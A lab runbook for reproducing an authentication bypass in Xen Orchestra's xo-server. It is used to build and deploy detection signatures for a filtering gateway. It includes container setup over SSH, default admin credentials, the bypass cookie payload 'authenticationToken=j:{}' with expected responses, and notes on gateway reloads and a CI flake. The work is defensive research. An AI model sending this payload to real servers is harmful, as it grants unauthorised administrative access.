# Xen Orchestra (xo-server) — lab runbook

Per-application notes for CVE-2026-133469 (Vates SA-2026-062 / GHSA-2r3w-c2vx-fv5g). The generic
pipeline is in `skills/exploit-signature-pipeline.md`; this file carries only what the generic
skill cannot: which image actually runs, what the image does not ship, and the walls that look like
the bug and are not.

## Running a victim on ff-apache02 (10.20.0.226)

The lab has no docker-on-the-node; it has podman behind the fleet key, and the community image
namespace is the only place to get a pinned xo-server without building the monorepo:

    ssh -i ~/.ssh/fleet_dispatch_key operator@10.20.0.226 'sudo -n podman pull docker.io/ronivay/xen-orchestra:5.211.1'
    ssh -i ~/.ssh/fleet_dispatch_key operator@10.20.0.226 \
      'sudo -n podman run -d --name ff-xo-133469 -p 8108:80 -e HTTP_PORT=80 docker.io/ronivay/xen-orchestra:5.211.1'

Measured commands and timings (2026-11-29): the pull is ~2.3 GB and takes 2-3 minutes; the
container's entrypoint renders `/etc/xo-server/config.toml` from `/xo-server.toml.j2` using
`HTTP_PORT`, starts redis, then starts xo-server under monit — **allow 15-20 s before the first
request or the listener answers connection-refused and the PoC records a wall that is not a
vulnerability**. `HTTP_PORT=80` with no `HTTPS_PORT` gives a plaintext listener, which is what the
`behind-lb-plain` gateway front needs (the drupal pair's topology choice, reused).

Tag facts, measured rather than assumed:

| image | package version | behaviour on `authenticationToken=j:%7B%7D` |
|---|---|---|
| `ronivay/xen-orchestra:5.211.1` | `5.211.1` | `307` → authenticated (pre-fix `_getAuthenticationToken`) |
| `ronivay/xen-orchestra:5.213.0` | `5.213.0` | `401 invalid credentials` (tree carries PR #10748's guard) |
| `ronivay/xen-orchestra:5.214.1`, `:latest` | newer | not used for this entry |

## Walls that are not the bug

1. **The version the CVE names is not the version that reproduces.** The CVE and Vates name
   xo-server 5.213.0 as affected (fixed in 5.213.1) — but the *image* tagged 5.213.0 already
   contains the fix:

       const isNonEmptyString = value => typeof value === 'string' && value.length !== 0
       ...
       if (!isNonEmptyString(tokenId)) { return }          // packages/xo-server/src/xo-mixins/authentication.mjs

   The build postdates the patch. Reading the shipped source before sending requests is what stops
   this from being read as "the CVE is wrong": use the image whose tree still has
   `first(properties ?? id)` (5.211.1) as the victim, and keep 5.213.0 beside it as the fixed twin.
   `lab/xo-133469/provision.sh` records the pair and the reason.

2. **npm cannot be used to pick a victim here.** `curl https://registry.npmjs.org/xo-server`
   reports `dist-tags.latest = 5.7.4` (measured), and the npm advisory line reads
   `<= 5.7.4, patched: none` — npm publishing stopped at 5.7.4 while the product moved on. Match
   the vendor's product versions (Xen Orchestra 6.x ↔ xo-server 5.2xx), not the npm registry.

3. **A Xen Orchestra with no tokens proves nothing.** `{}` is an *unfiltered* token lookup: with
   an empty token collection the lookup finds nothing and the answer is 401 for the bypass too. The
   image ships the default `admin@admin.net` / `admin` account but **no authentication token**, so
   the runbook's provisioning step is the same shape as `wp core install` in
   `lab/apps/wordpress.md`: mint a token first.

       curl -s -u admin@admin.net:admin -H 'Content-Type: application/json' -d '{}' -XPOST \
         http://127.0.0.1:8108/rest/v0/users/<uuid>/authentication_tokens      # -> 201 {"token":{...}}

4. **The redirect target moves between the twins, so take it from the answer, not from a guess.**
   The vulnerable twin's 307 for `/rest/v0/users/me` carries
   `Location: /rest/v0/users/35cf07ff-f521-4a25-ac06-a0f74182fa14` (recorded in
   `data/lab/poc-runs/CVE-2026-133469-20261129T0445Z/with-control/bodies/03.headers`, and the body
   repeats it as `Temporary Redirect. Redirecting to /rest/v0/users/<uuid>`); the 307 for the
   *listing* route is a different body (108 bytes, sha256 `c5e28a0c57016bed`) and the fixed twin
   answers 401 to `/rest/v0/users/me` altogether, so there is no Location to read there.
   (Corrected after the PR #42 review: this wall used to say the header was *absent* on both twins,
   which the recorded response headers contradict - an early ad-hoc probe on a route that no longer
   reproduced it had been written down as a property of the build. `lab/xo-133469/poc.py` mints its
   token through `/rest/v0/users/<uuid>/authentication_tokens`, which is why it never needs to parse
   a Location to know the uuid; the docstring's claim that `check` prints the header is the same
   kind of overstatement - `check` prints the status line, the body and the sha.)

5. **An authenticated answer and a *vulnerable* answer are different claims.** The separated pair
   is `token_raw_issued` versus `no-cookie` on each twin: on 5.211.1 the raw token the application
   issued answers `307` with sha256 `c5e28a0c57016bed` (108 bytes) and so do *both* empty-token
   spellings, byte for byte, while `no-cookie` and a bogus token answer `401` (`ae556ea2…`, 36
   bytes); on 5.213.0 the raw token still answers 307 (`eece51b045d3cbd6`) and both empty spellings
   answer 401 (`ae556ea2…`). Quoting the hash pairs is how the runbook wants the effect recorded
   rather than a bare status code.

       Do not carry over the older claim that `j:{"token":"…"}` on the *fixed* twin answers 307:
       the repo's evidence covers the raw-token form there (`check-patched.txt`) and the JSON form
       only as the bogus-token negative on the vulnerable twin (`token_json_bogus -> 401`). The
       ad-hoc probe that measured it (`/tmp/xo-token2.sh`, kept off the repo) is not reproducible
       from the tree, so the claim is dropped until it is re-measured by `poc.py`.

6. **A bogus non-empty token must stay rejected.** `j:{"token":"deadbeef…"}` answers `401` on the
   vulnerable victim too (measured) — if it answered 200, the victim would be accepting any cookie
   and the bypass would be an artefact of a loose front end. The store's `header_negative` fixtures
   carry it for exactly that reason.

## The request that proves it, and its negative controls

    # vulnerable victim :8108 (5.211.1)                     # fixed twin :8109 (5.213.0)
    GET /rest/v0/users/me/authentication_tokens             # 401 (baseline: route needs a credential)
    Cookie: authenticationToken=j:%7B%7D                    # 307 -> /rest/v0/users/35cf07ff-...  | 401
    Cookie: authenticationToken=j:{}                        # 307 -> same user, same body hash    | 401
    Cookie: authenticationToken=j:%7B%22token%22%3A%22deadbeef…%22%7D   # 401 on both twins
    Cookie: authenticationToken=<minted token>              # 307 on both (the control path works) | 307
    GET /                                                    # 302 -> /signin on both (benign control)

Reproduce with `python3 lab/xo-133469/poc.py check --target http://10.20.0.226:8108` (or the
`exploit` mode, which prints `EXPLOITED` / `NOT-VULNERABLE` and refuses to average mismatched
answers), and with `data/lab/poc-runs/CVE-2026-133469-20261129T0445Z/run-lab.sh` for the pair plus
the gateway A/B.

## Every other measured quirk worth keeping

* The container's HTTP responses on the REST API carry `{"error": "invalid credentials"}` (36 bytes)
  for every refused credential shape — the body is identical, so a matrix that hashes bodies can
  tell "no cookie" from "wrong cookie" but not from "empty JSON cookie on a fixed tree"; that is
  why the *pair* of victims, not the body, carries the argument.
* `POST /rest/v0/users/me/authentication_tokens` with Basic auth on 5.211.1 answers `307` (empty
  body) while 5.213.0 answers `201` with the token — use the canonical user path (wall 4) and the
  answer is the same on both.
* The vulnerable image's token record is what the bypass discloses (`last_uses` shows the IPs that
  used it), which is a useful audit signal for a real incident: an unexpected `last_uses` entry on
  a token whose owner you did not expect is the trace this attack leaves behind.

## Deploying the policy on this host, and the three walls in `bin/gateway-reload.sh`

The listener this CVE's signature runs behind on the deployment host is a *transient* systemd unit,
so its truth is in `systemctl show`, not in a unit file on disk:

    systemctl show fleet-filter-gateway -p ExecStart -p MainPID -p StandardOutput
    # ExecStart=... --policy /home/user/projects/fleet-filter/tmp/worktrees/CVE-2026-136716/var/deploy/policy.toml
    # WorkingDirectory=/home/user/projects/fleet-filter/tmp/worktrees/CVE-2026-136716
    # MainPID=2790222   StandardOutput=append
    # (the *path* is not in that property here - read it from the transient fragment,
    #  /run/systemd/transient/fleet-filter-gateway.service:
    #  StandardOutput=append:/home/user/projects/fleet-filter/tmp/worktrees/CVE-2026-136716/var/deploy/gateway.log)

Three things follow from that, each of which cost time in an earlier session:

1. **`--pid` needs the live MainPID, and the `gateway.pid` beside the policy can be a corpse.** The
   file said `2599691` while the unit's MainPID was `2790222` (a hand-started run from the day before,
   left behind when the process moved under systemd). `bin/gateway-reload.sh --pid <stale file>`
   signals a dead pid and says `could not signal the process in <file>` (`bin/gateway-reload.sh:40`) -
   which reads like "the gateway is not managed the way I think it is" and sent the previous session to
   `systemctl restart` (and polkit, and `sudo -n`). Write the real pid next to the policy, or read it
   from systemctl: `echo "$(systemctl show fleet-filter-gateway -p MainPID --value)" >
   var/deploy/gateway.pid`.
2. **`--log` is mandatory when the unit redirects stdout.** `--unit` mode greps `journalctl`, but this
   unit's stdout is `append:` a file, so the journal holds only systemd's own lines; the script then
   reports `no reload confirmation within ${TIMEOUT}s` on a reload that worked. Point `--log` at the
   `append:` target and the script returns the gateway's own line, which is the artifact worth
   keeping - it names the policy hash the process moved from and to (`bin/gateway-reload.sh:54`
   `RELOAD_LINE` is the pattern it accepts, taken from the binary's three print statements):

       bin/gateway-reload.sh --pid .../var/deploy/gateway.pid --log .../var/deploy/gateway.log
       gateway-reload: sent SIGHUP
       gateway-reload: confirmed: policy reload ok: policy version=behind-lb-plain-build01.lab \
         ... sha256=428f469422309891... -> ... sha256=859529e4551c08bf...

   A plain `kill -HUP <MainPID>` also works without polkit, because the process is owned by the same
   user; it is `systemctl kill/restart` that needs the polkit rule.
3. **`quarantine.map` is resolved against `WorkingDirectory`, and a missing file is tolerated in a way
   that hides itself.** The rendered policy says `map = "var/deploy/tarpit-ips.map"`; that file did not
   exist in the tree the unit runs from, so every start logged
   `map load failed (N total): var/deploy/tarpit-ips.map: No such file or directory (os error 2)` and
   classification fell back - visible only as `X-Fleet-Filter-Class: normal;source=fallback` on every
   response. Copying the repo's generated artifact (`var/tarpit-ips.map`, header-only) next to the
   policy makes the same header say `source=map` and the log line stop. Two cautions: the map's age is
   taken from a sibling `<map>.stamp` if present and from the **file mtime** otherwise
   (`gateway/src/classify.rs:map_generated_at`), with `map_max_age` defaulting to 3600 s
   (`gateway/src/policy/mod.rs:48`), so `cp -p` of a five-day-old artifact buys a *stale-map* verdict -
   copy without preserving mtime, or let the controller render it; and an IP-less map is still a
   correct empty quarantine set, it just proves nothing about tarpitting.

**The spot-check constant.** Any request carrying either declared cookie spelling through the listener
answers the gateway's inline exploit-probe page, 155 bytes,
`sha256 4db96015023ca475fac9c6fc7092b31344ae0725cee8dc39fb0e8be59af33476` with
`X-Fleet-Filter-Deception: exploit-probe`. The two spellings are two separate declared literals
(`j:%7B%7D` and `j:{}`), not one value folded into the other - case-folding explains only why `%7b%7d`
also matches `%7B%7D`, not why `{}` matches it; what the two requests share is the *response*, both
answering the same 155-byte page (`4db96015...`). Checking that hash is cheaper than
re-deriving the expected response, and a benign request from a fresh source (200, `Server:
Apache/2.4.71 (Debian)`, no `X-Fleet-Filter-Deception`) is the negative control that belongs with it.

**Whether the running policy is *this* store.** The rendered policy carries
`# store_sha256: <digest>` in its header; compare it with `sha256sum
controller/signatures/signatures.yaml`. When they differ, diff the store between the two commits before
assuming a detection is missing - in this instance the deployed file named `1e8a565f` while the store
hashed `e4d1f86f`, and every changed line between the two was a comment (verified by filtering the
store diff down to non-comment lines and getting no output), so the running rules were already the
current ones and only the stamp was stale.

## The wall that was not the CVE: a red `gate` on a PR that changed nothing to do with it

PR #42 sat unmerged for a session because `gate` was red while `bin/check.sh --all` was green in the
worktree, and the session before this one could not read the CI log (a stale cached token, 401) and
concluded "specific to the CI environment or the exported tree". It was neither: one test,
`tests/unit/test_claim_expiry.py`, asserted a result that depends on the wall clock (see
`lab/exploits/CVE-2026-133469/attempt-notes.md`, session 2). Two rules came out of it, both general:

* **Read the job log before ruling anything out.** `bin/github-token.py` mints a fresh installation
  token; `curl -H "Authorization: token $TOK" -L
  https://api.github.com/repos/17-of-12/fleet-filter/actions/jobs/<job_id>/logs` follows the redirect
  to the log. A check run's own `output.logs_url` is often null, and the cached token file goes stale
  after an hour - which is what made the previous session give up on it.
* **Compare the two interpreter rows in that log.** `check.sh` runs every test under each interpreter
  in `PYTHONS`; when one says FAIL and the other PASS on the same file, the assertion is measuring the
  interpreter (time, ordering, environment) and not the code. That is a flake to fix, not an
  environment to reproduce.
